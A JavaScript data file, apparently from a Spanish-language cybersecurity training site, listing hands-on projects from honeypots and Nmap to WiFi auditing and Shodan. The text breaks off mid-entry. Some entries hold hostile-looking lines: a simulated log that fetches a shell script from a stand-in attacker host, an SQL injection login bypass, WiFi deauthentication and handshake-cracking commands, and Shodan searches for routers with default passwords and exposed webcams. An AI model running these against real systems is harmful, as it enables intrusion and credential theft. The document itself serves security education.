export const PROJECTS = [
  // ── REDES ─────────────────────────────────────────────
  {
    id: 1, title: 'Honeypot SSH con Cowrie', level: 'beginner', cat: 'redes',
    tags: ['redes', 'defensa', 'SSH'], xp: 80,
    desc: 'Sistema trampa que simula ser un servidor SSH vulnerable. Captura ataques reales, registra credenciales probadas y payloads descargados sin exponer infraestructura real.',
    problem: 'Sin honeypot, los ataques llegan directo a producción. Cualquier conexión al honeypot es sospechosa por definición — cero falsos positivos.',
    tools: ['Cowrie', 'Docker', 'Python', 'T-Pot'],
    install: `git clone https://github.com/cowrie/cowrie
cd cowrie
python3 -m venv env && source env/bin/activate
pip install -r requirements.txt
cp etc/cowrie.cfg.dist etc/cowrie.cfg
# Editar: listen_port = 2222
bin/cowrie start`,
    steps: [
      { title: 'Instalar dependencias', desc: 'Python 3.8+, git y librerías del sistema.', code: 'sudo apt update && sudo apt install -y git python3-venv python3-dev libssl-dev libffi-dev' },
      { title: 'Clonar e instalar', desc: 'Crea el entorno virtual aislado.', code: 'git clone https://github.com/cowrie/cowrie && cd cowrie\npython3 -m venv env && source env/bin/activate\npip install -r requirements.txt' },
      { title: 'Configurar y arrancar', desc: 'Copia la config base y lanza el honeypot.', code: 'cp etc/cowrie.cfg.dist etc/cowrie.cfg\nbin/cowrie start' },
      { title: 'Redirigir puerto 22', desc: 'Redirige SSH real al honeypot.', code: 'sudo iptables -t nat -A PREROUTING -p tcp --dport 22 -j REDIRECT --to-port 2222' },
    ],
    checks: [
      'ss -tlnp | grep 2222  →  LISTEN',
      'bin/cowrie status  →  running',
      'ssh -p 2222 root@localhost  →  aparece en cowrie.log',
      'tail -f var/log/cowrie/cowrie.log  →  registra conexiones',
    ],
    usecases: ['Detectar escaneos de bots automáticos', 'Capturar credenciales usadas en ataques', 'Analizar payloads y malware descargado'],
    term: [
      { cls: 'dim', text: '[*] Cowrie 2.5.0 iniciado en 0.0.0.0:2222' },
      { cls: 'dim', text: '[*] Esperando conexiones...' },
      { cls: 'warn', text: '[!] Conexión: 185.220.101.47:54231' },
      { cls: 'warn', text: '[!] Login attempt: root / password123  FAIL' },
      { cls: 'ok', text: '[+] Login capturado: root / qwerty123' },
      { cls: 'ok', text: '[+] CMD: wget http://evil.ru/shell.sh' },
      { cls: 'ok', text: '[+] Payload guardado: downloads/shell.sh' },
    ],
    resources: [
      { name: 'Cowrie Docs', url: 'https://cowrie.readthedocs.io' },
      { name: 'T-Pot Platform', url: 'https://github.com/telekom-security/tpotce' },
      { name: 'TryHackMe', url: 'https://tryhackme.com' },
    ],
  },
  {
    id: 2, title: 'Escaneo de red con Nmap', level: 'beginner', cat: 'redes',
    tags: ['redes', 'reconocimiento'], xp: 60,
    desc: 'Descubre hosts activos, puertos abiertos, servicios en ejecución y sistemas operativos en cualquier segmento de red. Base de todo reconocimiento en pentesting.',
    problem: 'Antes de atacar o defender una red necesitas saber qué hay en ella. Nmap es la herramienta estándar del sector.',
    tools: ['Nmap', 'NSE Scripts', 'python-nmap'],
    install: `sudo apt install nmap -y\nnmap --version\n\n# Python binding (opcional)\npip install python-nmap`,
    steps: [
      { title: 'Instalar Nmap', desc: 'Disponible en todos los repositorios estándar.', code: 'sudo apt install nmap -y\nnmap --version' },
      { title: 'Descubrir hosts', desc: 'Detecta qué hosts están activos en la red.', code: 'nmap -sn 192.168.1.0/24' },
      { title: 'Escaneo de servicios', desc: 'Identifica versiones de software en puertos abiertos.', code: 'nmap -sV -sC 192.168.1.100' },
      { title: 'Escaneo completo', desc: 'Detección de OS, traceroute y scripts NSE.', code: 'nmap -A -T4 -oN resultado.txt 192.168.1.100' },
    ],
    checks: [
      'nmap --version  →  Nmap 7.x',
      'nmap -sn 192.168.1.0/24  →  hosts detectados',
      'resultado.txt generado correctamente',
      'nmap -sV  →  versiones de servicios visibles',
    ],
    usecases: ['Inventario de activos en red corporativa', 'Detección de servicios no autorizados', 'Reconocimiento previo a un pentest'],
    term: [
      { cls: 'dim', text: '[*] Nmap 7.94 — escaneo 192.168.1.0/24' },
      { cls: 'ok', text: '[+] Host: 192.168.1.1  router (gateway)' },
      { cls: 'dim', text: '[>] 22/tcp   open  ssh    OpenSSH 8.9' },
      { cls: 'dim', text: '[>] 80/tcp   open  http   nginx 1.24' },
      { cls: 'dim', text: '[>] 443/tcp  open  https' },
      { cls: 'ok', text: '[+] 12 hosts activos | scan: 89.3s' },
    ],
    resources: [
      { name: 'Nmap.org', url: 'https://nmap.org' },
      { name: 'NSE Scripts DB', url: 'https://nmap.org/nsedoc/' },
    ],
  },

  // ── MALWARE ───────────────────────────────────────────
  {
    id: 3, title: 'Sandbox de malware con Cuckoo', level: 'intermediate', cat: 'malware',
    tags: ['malware', 'sandbox', 'análisis'], xp: 120,
    desc: 'Entorno de análisis dinámico completamente aislado. Ejecuta muestras sospechosas y observa comportamiento: red, sistema de archivos, registro, procesos.',
    problem: 'Analizar malware en un sistema real es suicida. Cuckoo crea VMs desechables donde el malware ejecuta sin poder escapar al host ni a internet.',
    tools: ['Cuckoo Sandbox', 'VirtualBox', 'Python', 'tcpdump'],
    install: `sudo apt install python3 python3-pip git mongodb tcpdump -y\npip install cuckoo\ncuckoo init\ncuckoo community\ncuckoo -d`,
    steps: [
      { title: 'Preparar el host', desc: 'Ubuntu 20.04 recomendado.', code: 'sudo apt install python3-pip mongodb libffi-dev libssl-dev tcpdump -y' },
      { title: 'Instalar Cuckoo', desc: 'Instala y descarga firmas de la comunidad.', code: 'pip install cuckoo\ncuckoo init\ncuckoo community' },
      { title: 'Configurar VirtualBox', desc: 'Crea una VM Windows con el agente Cuckoo.', code: 'sudo apt install virtualbox -y\n# Instalar agente dentro de la VM Windows:\n# python agent.py' },
      { title: 'Enviar muestra', desc: 'Lanza y analiza un archivo.', code: 'cuckoo -d\n# En otra terminal:\ncuckoo submit --timeout 120 muestra.exe' },
    ],
    checks: [
      'cuckoo community  →  firmas descargadas',
      'VirtualBox VM con agente corriendo',
      'cuckoo -d  →  sin errores críticos',
      'Reporte en storage/analyses/<id>/reports/report.json',
    ],
    usecases: ['Análisis de adjuntos de email sospechosos', 'Estudio de comportamiento de ransomware', 'Extracción de IOCs (IPs, dominios, hashes)'],
    term: [
      { cls: 'dim', text: '[*] Cuckoo Sandbox 2.0.7' },
      { cls: 'dim', text: '[*] Task #1: muestra.exe  →  VM Windows7' },
      { cls: 'warn', text: '[!] Proceso creado: cmd.exe (PID 1284)' },
      { cls: 'warn', text: '[!] Registry write: HKCU\\Run\\malware' },
      { cls: 'warn', text: '[!] Conexión saliente: 185.220.x.x:443' },
      { cls: 'ok', text: '[+] Reporte generado: report.json' },
    ],
    resources: [
      { name: 'Cuckoo Docs', url: 'https://cuckoo.readthedocs.io' },
      { name: 'Any.run', url: 'https://any.run' },
    ],
  },
  {
    id: 4, title: 'Ingeniería inversa con Ghidra', level: 'intermediate', cat: 'malware',
    tags: ['malware', 'reverse eng.', 'RE'], xp: 150,
    desc: 'Ingeniería inversa de binarios sin ejecutarlos. Ghidra descompila executables a pseudocódigo C legible para entender qué hace un malware de forma segura.',
    problem: 'El análisis dinámico es lento y arriesgado. Ghidra permite entender el código sin ejecutarlo, ideal para malware evasivo o polimórfico.',
    tools: ['Ghidra', 'Java JDK', 'YARA', 'strings'],
    install: `sudo apt install default-jdk -y\nwget https://github.com/NationalSecurityAgency/ghidra/releases/download/Ghidra_11.0_build/ghidra_11.0_PUBLIC_20231222.zip\nunzip ghidra_11.0_PUBLIC_20231222.zip\ncd ghidra_11.0_PUBLIC\n./ghidraRun`,
    steps: [
      { title: 'Instalar Java y Ghidra', desc: 'Ghidra requiere Java 17+.', code: 'sudo apt install default-jdk -y && java --version' },
      { title: 'Importar binario', desc: 'File → Import File → seleccionar el ejecutable.', code: '# En GUI: File > Import File\n# Ghidra detecta formato (PE, ELF, Mach-O)\n# Acepta análisis automático inicial' },
      { title: 'Analizar strings', desc: 'Busca strings sospechosos: URLs, IPs, registry keys.', code: '# Window > Defined Strings\nstrings binario.exe | grep -E "(http|cmd|exec|pass)"' },
      { title: 'Ver decompiler', desc: 'Pseudocódigo C legible de cualquier función.', code: '# Window > Decompiler\n# Click en función main() o WinMain()' },
    ],
    checks: [
      './ghidraRun  →  GUI abre sin errores',
      'Binario importado y analizado',
      'Strings sospechosos identificados',
      'Decompiler muestra pseudocódigo C',
    ],
    usecases: ['Entender ransomware antes de ejecutarlo', 'Encontrar C2 hardcodeados en malware', 'Extraer algoritmos de cifrado custom'],
    term: [
      { cls: 'dim', text: '[*] Ghidra 11.0 — análisis estático' },
      { cls: 'dim', text: '[>] Importando: malware.exe (PE32+)' },
      { cls: 'warn', text: '[!] String: "http://185.220.101.x/beacon"' },
      { cls: 'warn', text: '[!] String: "HKCU\\Software\\Microsoft\\Windows\\Run"' },
      { cls: 'ok', text: '[+] C2 hardcodeado identificado' },
      { cls: 'ok', text: '[+] Función cifrado: AES-128 CBC' },
    ],
    resources: [
      { name: 'Ghidra NSA', url: 'https://ghidra-sre.org' },
      { name: 'FLARE VM', url: 'https://github.com/mandiant/flare-vm' },
    ],
  },

  // ── CRIPTO ────────────────────────────────────────────
  {
    id: 5, title: 'Cifrado de archivos AES-256', level: 'beginner', cat: 'cripto',
    tags: ['cripto', 'Python', 'AES'], xp: 70,
    desc: 'Implementa cifrado simétrico AES-256 en Python. Aprende modos de operación (CBC, GCM) y gestión segura de claves.',
    problem: 'Guardar datos sensibles en claro es una negligencia. AES-256 es el estándar de cifrado usado por bancos y gobiernos.',
    tools: ['Python', 'cryptography', 'OpenSSL'],
    install: `pip install cryptography\n\n# Verificar\npython3 -c "from cryptography.fernet import Fernet; print('OK')"`,
    steps: [
      { title: 'Instalar librería', desc: 'La librería cryptography de PyCA es el estándar.', code: 'pip install cryptography' },
      { title: 'Generar clave', desc: 'La clave debe guardarse de forma segura.', code: 'from cryptography.fernet import Fernet\nclave = Fernet.generate_key()\nwith open("clave.key","wb") as f: f.write(clave)' },
      { title: 'Cifrar archivo', desc: 'Cifra cualquier archivo con la clave generada.', code: 'f = Fernet(clave)\nwith open("secreto.txt","rb") as fi:\n    cifrado = f.encrypt(fi.read())\nwith open("secreto.enc","wb") as fo: fo.write(cifrado)' },
      { title: 'Descifrar', desc: 'Descifra con la misma clave.', code: 'descifrado = f.decrypt(open("secreto.enc","rb").read())\nopen("restaurado.txt","wb").write(descifrado)' },
    ],
    checks: [
      'python3 -c "from cryptography.fernet import Fernet"  →  OK',
      'secreto.enc != secreto.txt (bytes distintos)',
      'md5sum secreto.txt == md5sum restaurado.txt',
    ],
    usecases: ['Proteger backups y datos en reposo', 'Entender cómo funciona el ransomware', 'Base para comunicaciones cifradas'],
    term: [
      { cls: 'dim', text: '[*] Generando clave AES-256 (Fernet)...' },
      { cls: 'ok', text: '[+] key.key guardada (44 bytes base64)' },
      { cls: 'dim', text: '[*] Cifrando secreto.txt (3.2 KB)...' },
      { cls: 'ok', text: '[+] secreto.enc generado (3.4 KB)' },
      { cls: 'ok', text: '[OK] md5sum coincide — descifrado correcto' },
    ],
    resources: [
      { name: 'Cryptography.io', url: 'https://cryptography.io' },
      { name: 'CryptoHack', url: 'https://cryptohack.org' },
    ],
  },
  {
    id: 6, title: 'PKI: infraestructura de clave pública', level: 'intermediate', cat: 'cripto',
    tags: ['cripto', 'PKI', 'TLS', 'certificados'], xp: 110,
    desc: 'Monta una Autoridad Certificadora propia con OpenSSL. Emite certificados TLS para servidores internos y entiende la cadena de confianza real detrás de HTTPS.',
    problem: 'La mayoría depende de CAs externas sin entender cómo funciona la confianza TLS. Montar tu CA revela qué hay detrás del candado verde.',
    tools: ['OpenSSL', 'cfssl', 'Vault', 'nginx'],
    install: `openssl version\nmkdir -p ~/myCA/{certs,private,newcerts}\ncd ~/myCA && echo 01 > serial && touch index.txt`,
    steps: [
      { title: 'Crear CA raíz', desc: 'Genera la clave privada y certificado autofirmado.', code: 'openssl genrsa -aes256 -out private/ca.key 4096\nopenssl req -x509 -new -key private/ca.key \\\n  -sha256 -days 3650 -out certs/ca.crt \\\n  -subj "/CN=MyCA/O=Lab/C=ES"' },
      { title: 'Generar CSR', desc: 'El servidor genera su clave y solicita firma.', code: 'openssl genrsa -out server.key 2048\nopenssl req -new -key server.key -out server.csr \\\n  -subj "/CN=servidor.local/O=Lab"' },
      { title: 'Firmar certificado', desc: 'La CA firma el CSR y emite el certificado.', code: 'openssl x509 -req -in server.csr \\\n  -CA certs/ca.crt -CAkey private/ca.key \\\n  -CAcreateserial -out server.crt -days 365' },
      { title: 'Verificar cadena', desc: 'Comprueba que el certificado es válido.', code: 'openssl verify -CAfile certs/ca.crt server.crt\n# Resultado esperado: server.crt: OK' },
    ],
    checks: [
      'openssl x509 -in server.crt -text  →  datos correctos',
      'openssl verify -CAfile ca.crt server.crt  →  OK',
      'openssl s_client -connect servidor:443  →  válido',
    ],
    usecases: ['TLS interno para microservicios', 'Entender MITM y ataques a la cadena de confianza', 'Entornos de lab con HTTPS real'],
    term: [
      { cls: 'dim', text: '[*] Generando CA root (RSA 4096)...' },
      { cls: 'ok', text: '[+] private/ca.key generada' },
      { cls: 'ok', text: '[+] certs/ca.crt emitido (10 años)' },
      { cls: 'dim', text: '[*] Firmando server.csr...' },
      { cls: 'ok', text: '[+] server.crt emitido (365 días)' },
      { cls: 'ok', text: '[OK] openssl verify  →  server.crt: OK' },
    ],
    resources: [
      { name: 'OpenSSL Docs', url: 'https://www.openssl.org/docs/' },
      { name: 'SSL Labs', url: 'https://ssllabs.com' },
    ],
  },

  // ── WEB ───────────────────────────────────────────────
  {
    id: 7, title: 'Auditoría web con Burp Suite', level: 'beginner', cat: 'web',
    tags: ['web', 'OWASP', 'pentest', 'proxy'], xp: 90,
    desc: 'Intercepta, modifica y analiza el tráfico HTTP/S entre tu navegador y aplicaciones web. Herramienta central en cualquier pentest web.',
    problem: 'Las vulnerabilidades web (XSS, SQLi, IDOR) son invisibles desde el navegador. Burp actúa como proxy MitM para ver y manipular cada request.',
    tools: ['Burp Suite', 'OWASP ZAP', 'FoxyProxy', 'Firefox'],
    install: `# Descargar: https://portswigger.net/burp/communitydownload\nchmod +x burpsuite_community_*.sh\n./burpsuite_community_*.sh\n\n# Configurar proxy en Firefox:\n# Preferencias > Red > Manual proxy: 127.0.0.1:8080`,
    steps: [
      { title: 'Instalar y configurar proxy', desc: 'Descarga Burp Community y configura Firefox.', code: '# Firefox: about:preferences > Network Settings\n# Manual proxy: 127.0.0.1 puerto 8080' },
      { title: 'Instalar certificado CA', desc: 'Burp intercepta HTTPS con su propio certificado.', code: '# Con Burp corriendo: navegar a http://burpsuite\n# Descargar CA Certificate\n# Firefox: about:preferences#privacy > Importar' },
      { title: 'Interceptar requests', desc: 'Activa Intercept y navega por la aplicación.', code: '# Proxy tab > Intercept > ON\n# Navega a tu aplicación\n# Cada request aparece para modificar' },
      { title: 'Usar Repeater', desc: 'Envía requests modificados para probar vulnerabilidades.', code: "# Click derecho en request > Send to Repeater\n# Prueba: ' OR 1=1-- en campos de login" },
    ],
    checks: [
      'Burp escucha en 127.0.0.1:8080',
      'Firefox pasa tráfico por Burp (HTTP history)',
      'HTTPS interceptado sin errores de certificado',
      'Repeater envía requests correctamente',
    ],
    usecases: ['Encontrar SQLi, XSS, IDOR', 'Manipular cookies y tokens de sesión', 'Automatizar fuerza bruta con Intruder'],
    term: [
      { cls: 'dim', text: '[*] Burp Suite Community 2024.x' },
      { cls: 'dim', text: '[*] Proxy escuchando en 127.0.0.1:8080' },
      { cls: 'warn', text: "[REQ] POST /login  username=admin' OR 1=1--" },
      { cls: 'ok', text: '[+] HTTP 200 OK — bypass de autenticación' },
      { cls: 'ok', text: '[+] SQLi confirmada en /login' },
    ],
    resources: [
      { name: 'PortSwigger Web Academy', url: 'https://portswigger.net/web-security' },
      { name: 'OWASP Top 10', url: 'https://owasp.org/www-project-top-ten/' },
    ],
  },
  {
    id: 8, title: 'Auditoría de contratos inteligentes', level: 'advanced', cat: 'web',
    tags: ['web', 'blockchain', 'Web3', 'Solidity'], xp: 180,
    desc: 'Analiza contratos Ethereum en busca de reentrancy, overflow, access control bugs. El equivalente Web3 del pentest web tradicional.',
    problem: 'Los contratos manejan millones en crypto y son inmutables. Un bug puede significar el drenado total del contrato.',
    tools: ['Slither', 'Mythril', 'Foundry', 'Hardhat'],
    install: `pip install slither-analyzer mythril\nslither --version && myth version\n\n# Foundry\ncurl -L https://foundry.paradigm.xyz | bash\nfoundryup`,
    steps: [
      { title: 'Instalar herramientas', desc: 'Slither para análisis estático, Mythril para profundo.', code: 'pip install slither-analyzer mythril' },
      { title: 'Análisis con Slither', desc: 'Detecta vulnerabilidades conocidas en segundos.', code: 'slither contrato.sol\nslither . --print human-summary' },
      { title: 'Análisis con Mythril', desc: 'Análisis simbólico profundo.', code: 'myth analyze contrato.sol -t 60' },
      { title: 'Testing con Foundry', desc: 'Escribe tests de seguridad en Solidity.', code: 'forge init mi_proyecto && cd mi_proyecto\nforge test -v' },
    ],
    checks: [
      'slither --version  →  OK',
      'myth version  →  Mythril v0.x',
      'slither contrato.sol  →  vulnerabilidades listadas',
      'forge test  →  tests pasan',
    ],
    usecases: ['Auditoría pre-deployment de contratos DeFi', 'Encontrar reentrancy como el hack de The DAO', 'Verificar access control en multisig'],
    term: [
      { cls: 'dim', text: '[*] Slither 0.10.x — analizando Vault.sol' },
      { cls: 'warn', text: '[!] Reentrancy detectada: función withdraw()' },
      { cls: 'warn', text: '[!] Missing zero-check: constructor param' },
      { cls: 'ok', text: '[+] 2 vulnerabilidades HIGH encontradas' },
      { cls: 'ok', text: '[+] Reporte: slither_report.json' },
    ],
    resources: [
      { name: 'Slither GitHub', url: 'https://github.com/crytic/slither' },
      { name: 'Damn Vulnerable DeFi', url: 'https://www.damnvulnerabledefi.xyz' },
    ],
  },

  // ── FORENSE ───────────────────────────────────────────
  {
    id: 9, title: 'Análisis forense con Autopsy', level: 'beginner', cat: 'forense',
    tags: ['forense', 'análisis', 'evidencias'], xp: 85,
    desc: 'Examina imágenes de disco, recupera archivos borrados y extrae evidencias digitales con la herramienta forense más usada en investigaciones reales.',
    problem: 'Sin herramientas forenses, las evidencias se pierden o contaminan. Autopsy permite analizar sin modificar el original.',
    tools: ['Autopsy', 'Sleuth Kit', 'dd', 'md5sum'],
    install: `sudo apt install sleuthkit autopsy -y\n\n# Crear imagen de práctica\nsudo dd if=/dev/sdb of=~/disco.img bs=4M status=progress\nmd5sum ~/disco.img > ~/disco.img.md5`,
    steps: [
      { title: 'Crear imagen forense', desc: 'Nunca analices el disco original.', code: 'sudo dd if=/dev/sdb of=disco.img bs=4M status=progress\nmd5sum disco.img | tee disco.img.md5' },
      { title: 'Lanzar Autopsy', desc: 'Autopsy es una GUI web local.', code: 'autopsy\n# Abrir: http://localhost:9999/autopsy' },
      { title: 'Crear caso y analizar', desc: 'Crea el caso y añade la imagen.', code: '# New Case > Add Image > disco.img\n# Módulos: File Type ID, Keyword Search, Web Artifacts' },
      { title: 'Exportar evidencias', desc: 'Documenta hallazgos para el informe.', code: '# Generate Report > HTML Report' },
    ],
    checks: [
      'autopsy  →  abre en localhost:9999',
      'Imagen dd creada y md5 guardado',
      'Archivos borrados aparecen en análisis',
      'Reporte HTML exportado correctamente',
    ],
    usecases: ['Investigación de incidentes de seguridad', 'Recuperación de archivos borrados', 'Análisis de actividad en sistemas comprometidos'],
    term: [
      { cls: 'dim', text: '[*] Autopsy 4.21 — analizando disco.img' },
      { cls: 'dim', text: '[*] Módulo: File Type Identification' },
      { cls: 'ok', text: '[+] Archivos recuperados (borrados): 847' },
      { cls: 'warn', text: '[!] Keyword match: "password" en 12 archivos' },
      { cls: 'ok', text: '[+] Reporte: case_report.html' },
    ],
    resources: [
      { name: 'Autopsy.com', url: 'https://www.autopsy.com' },
      { name: 'Sleuth Kit', url: 'https://www.sleuthkit.org' },
    ],
  },
  {
    id: 10, title: 'Análisis de RAM con Volatility', level: 'intermediate', cat: 'forense',
    tags: ['forense', 'RAM', 'malware', 'memoria'], xp: 130,
    desc: 'Extrae información de volcados de RAM: procesos ocultos, conexiones de red, credenciales en memoria, malware fileless residente.',
    problem: 'El malware avanzado vive solo en RAM. Sin análisis de memoria, procesos ocultos y shells reversas son completamente invisibles.',
    tools: ['Volatility 3', 'WinPmem', 'LiME', 'Python'],
    install: `git clone https://github.com/volatilityfoundation/volatility3\ncd volatility3\npip install -r requirements.txt`,
    steps: [
      { title: 'Instalar Volatility 3', desc: 'No requiere perfiles manuales como v2.', code: 'git clone https://github.com/volatilityfoundation/volatility3\ncd volatility3 && pip install -r requirements.txt' },
      { title: 'Capturar RAM', desc: 'Captura la RAM del sistema vivo.', code: '# Windows: winpmem_mini_x64.exe memoria.raw\n# Linux: sudo insmod lime.ko "path=/tmp/mem.lime format=lime"' },
      { title: 'Listar procesos', desc: 'Detecta procesos incluyendo los ocultos por rootkits.', code: 'python3 vol.py -f memoria.raw windows.pslist\npython3 vol.py -f memoria.raw windows.psscan' },
      { title: 'Analizar red', desc: 'Conexiones activas y dumps de procesos sospechosos.', code: 'python3 vol.py -f memoria.raw windows.netscan\npython3 vol.py -f memoria.raw windows.dumpfiles --pid 1234' },
    ],
    checks: [
      'python3 vol.py -h  →  sin errores',
      'windows.pslist  →  lista de procesos',
      'windows.netscan  →  conexiones de red',
      'Proceso sospechoso identificado y dumpeado',
    ],
    usecases: ['Detectar malware fileless en RAM', 'Extraer credenciales de lsass.exe', 'Análisis post-incidente'],
    term: [
      { cls: 'dim', text: '[*] Volatility 3.x — memoria.raw (4GB)' },
      { cls: 'warn', text: '[!] Proceso sospechoso: svch0st.exe (PID 4821)' },
      { cls: 'warn', text: '[!] Conexión: 192.168.1.50 → 185.220.x.x:4444' },
      { cls: 'ok', text: '[+] Shell reversa identificada' },
      { cls: 'ok', text: '[+] Dump guardado: pid.4821.dmp' },
    ],
    resources: [
      { name: 'Volatility Foundation', url: 'https://volatilityfoundation.org' },
      { name: 'MemLabs CTF', url: 'https://github.com/stuxnet999/MemLabs' },
    ],
  },

  // ── WIFI ──────────────────────────────────────────────
  {
    id: 11, title: 'Auditoría WiFi con Aircrack-ng', level: 'beginner', cat: 'wifi',
    tags: ['wifi', 'wireless', 'WPA2'], xp: 75,
    desc: 'Captura el handshake WPA2 de tu propia red, analiza su fortaleza y aprende por qué las contraseñas débiles son un riesgo real.',
    problem: 'Millones de redes WiFi usan WPA2 con contraseñas débiles. Este proyecto demuestra el ataque para que puedas defender correctamente.',
    tools: ['Aircrack-ng', 'Airmon-ng', 'Hashcat', 'Kali Linux'],
    install: `sudo apt install aircrack-ng -y\nsudo airmon-ng\n\n# Wordlist\nsudo apt install wordlists -y\ngunzip /usr/share/wordlists/rockyou.txt.gz`,
    steps: [
      { title: 'Activar modo monitor', desc: 'El adaptador debe soportar modo monitor.', code: 'sudo airmon-ng start wlan0\niwconfig wlan0mon' },
      { title: 'Escanear redes', desc: 'Identifica el canal y BSSID de tu red.', code: 'sudo airodump-ng wlan0mon' },
      { title: 'Capturar handshake', desc: 'Espera o fuerza reconexión de un cliente.', code: 'sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w handshake wlan0mon\n# Deauth (forzar reconexión):\nsudo aireplay-ng -0 2 -a AA:BB:CC:DD:EE:FF wlan0mon' },
      { title: 'Crackear handshake', desc: 'Ataque de diccionario contra el handshake.', code: 'aircrack-ng handshake.cap -w /usr/share/wordlists/rockyou.txt' },
    ],
    checks: [
      'airodump-ng wlan0mon  →  detecta redes',
      '[WPA handshake] visible en captura',
      'aircrack-ng carga .cap sin errores',
    ],
    usecases: ['Comprobar si tu WiFi es débil', 'Entender por qué WPS es peligroso', 'Aprender defensa: WPA3 y contraseñas fuertes'],
    term: [
      { cls: 'dim', text: '[*] Monitor mode: wlan0mon activo' },
      { cls: 'dim', text: '[SCAN] HomeNetwork  ch6  WPA2  -63dBm' },
      { cls: 'warn', text: '[*] Esperando WPA handshake...' },
      { cls: 'ok', text: '[+] WPA handshake: AA:BB:CC:DD:EE:FF' },
      { cls: 'ok', text: '[KEY FOUND] [ mi_pass_debil ]' },
    ],
    resources: [
      { name: 'Aircrack-ng', url: 'https://www.aircrack-ng.org' },
      { name: 'Hashcat WiFi', url: 'https://hashcat.net/wiki/' },
    ],
  },
  {
    id: 12, title: 'Detección de rogue APs con Kismet', level: 'intermediate', cat: 'wifi',
    tags: ['wifi', 'wireless', 'monitoreo', 'IDS'], xp: 100,
    desc: 'Monitorea el espectro WiFi en busca de puntos de acceso no autorizados, ataques de evil twin y dispositivos anómalos en tu entorno.',
    problem: 'Un atacante puede montar un AP falso que imita tu red. Sin monitoreo del espectro, nadie se entera hasta que el daño está hecho.',
    tools: ['Kismet', 'Wireshark', 'Python'],
    install: `sudo apt install kismet -y\nsudo usermod -aG kismet $USER\nkismet -c wlan0`,
    steps: [
      { title: 'Instalar Kismet', desc: 'IDS wireless pasivo — solo escucha, no emite.', code: 'sudo apt install kismet -y\nsudo usermod -aG kismet $USER' },
      { title: 'Lanzar y acceder', desc: 'Web UI en localhost:2501.', code: 'kismet -c wlan0\n# Abrir: http://localhost:2501\n# User: kismet | Pass: kismet' },
      { title: 'Definir red legítima', desc: 'Registra los APs conocidos para detectar anomalías.', code: '# kismet.conf:\n# ssidtracker=true' },
      { title: 'Configurar alertas', desc: 'Alertas para rogue APs y ataques de deauth.', code: '# kismet_alerts.conf:\n# APSPOOF — AP que cambia de BSSID\n# DEAUTHFLOOD — ataque detectado' },
    ],
    checks: [
      'kismet  →  arranca sin errores',
      'Web UI accesible en localhost:2501',
      'Redes WiFi cercanas visibles en el mapa',
      'Alerta DEAUTHFLOOD se dispara con aireplay',
    ],
    usecases: ['Detección de evil twin en entornos corporativos', 'Inventario de dispositivos WiFi', 'Detección de herramientas de hacking activas'],
    term: [
      { cls: 'dim', text: '[*] Kismet 2023.x — escuchando en wlan0' },
      { cls: 'ok', text: '[+] 14 redes detectadas en el área' },
      { cls: 'warn', text: '[!] ROGUE AP: "Empresa_WiFi" BSSID desconocido' },
      { cls: 'warn', text: '[!] DEAUTHFLOOD desde 11:22:33:44:55' },
      { cls: 'ok', text: '[+] Alerta exportada a SIEM' },
    ],
    resources: [
      { name: 'Kismet', url: 'https://www.kismetwireless.net' },
    ],
  },

  // ── IoT ───────────────────────────────────────────────
  {
    id: 13, title: 'Análisis de firmware de router', level: 'intermediate', cat: 'iot',
    tags: ['iot', 'firmware', 'RE', 'hardware'], xp: 140,
    desc: 'Extrae y analiza el firmware de un router buscando credenciales hardcodeadas, backdoors, claves privadas y versiones vulnerables de BusyBox.',
    problem: 'La mayoría de routers contienen credenciales hardcodeadas o versiones antiguas con CVEs conocidos que ningún usuario conoce.',
    tools: ['Binwalk', 'Firmware Mod Kit', 'Ghidra', 'strings'],
    install: `sudo apt install binwalk squashfs-tools -y\npip install binwalk\n\n# Descargar firmware de práctica desde el fabricante`,
    steps: [
      { title: 'Descargar firmware', desc: 'Descarga el firmware oficial del fabricante (.bin).', code: 'wget https://static.tp-link.com/firmware.bin\nmd5sum firmware.bin' },
      { title: 'Analizar con Binwalk', desc: 'Identifica sistemas de archivos embebidos.', code: 'binwalk firmware.bin\nbinwalk -e firmware.bin' },
      { title: 'Buscar secretos', desc: 'Credenciales hardcodeadas, claves privadas.', code: 'grep -r "password\\|passwd\\|secret" .\nfind . -name "*.key" -o -name "*.pem"' },
      { title: 'Identificar binarios vulnerables', desc: 'Compara versiones con CVEs conocidos.', code: 'find . -name "busybox" -exec strings {} \\; | grep "BusyBox v"' },
    ],
    checks: [
      'binwalk firmware.bin  →  identifica filesystems',
      'binwalk -e  →  directorio extraído',
      'squashfs-root/ contiene filesystem Linux',
    ],
    usecases: ['Auditoría de dispositivos IoT propios', 'Bug bounty en routers y cámaras IP', 'Entender errores graves de fabricantes'],
    term: [
      { cls: 'dim', text: '[*] Binwalk 2.x — analizando firmware.bin' },
      { cls: 'dim', text: '[>] 0x0001C000  SquashFS filesystem' },
      { cls: 'ok', text: '[+] SquashFS extraído → squashfs-root/' },
      { cls: 'warn', text: '[!] Credencial hardcodeada: admin:admin123' },
      { cls: 'warn', text: '[!] BusyBox v1.19.4 — CVE-2022-28391' },
    ],
    resources: [
      { name: 'Binwalk', url: 'https://github.com/ReFirmLabs/binwalk' },
      { name: 'IoT Security Foundation', url: 'https://www.iotsecurityfoundation.org' },
    ],
  },
  {
    id: 14, title: 'OSINT con Shodan', level: 'intermediate', cat: 'iot',
    tags: ['iot', 'OSINT', 'Shodan', 'reconocimiento'], xp: 95,
    desc: 'Usa Shodan para descubrir dispositivos IoT expuestos: cámaras, routers, PLCs. Aprende qué datos tuyos son visibles desde fuera.',
    problem: 'Millones de dispositivos están expuestos a internet sin protección. Shodan los indexa — si tu cámara aparece ahí, cualquiera puede intentar conectarse.',
    tools: ['Shodan CLI', 'Python shodan', 'Censys'],
    install: `pip install shodan\nshodan init TU_API_KEY\n\n# Plan gratuito en shodan.io`,
    steps: [
      { title: 'Obtener API key', desc: 'Plan gratuito con búsquedas limitadas.', code: '# Registrarse en https://account.shodan.io\nshodan init TU_API_KEY_AQUI' },
      { title: 'Buscar dispositivos', desc: 'Ejemplos de búsquedas que encuentran dispositivos vulnerables.', code: 'shodan search "default password router"\nshodan search "webcam has_screenshot:true"\nshodan host TU_IP_PUBLICA' },
      { title: 'Analizar tu exposición', desc: 'Comprueba qué servicios tuyos son visibles.', code: 'curl ifconfig.me\nshodan host $(curl -s ifconfig.me)' },
      { title: 'API Python', desc: 'Automatiza búsquedas y alertas.', code: 'import shodan\napi = shodan.Shodan("TU_API_KEY")\nresults = api.search("port:23 telnet")\nfor r in results["matches"]:\n    print(r["ip_str"])' },
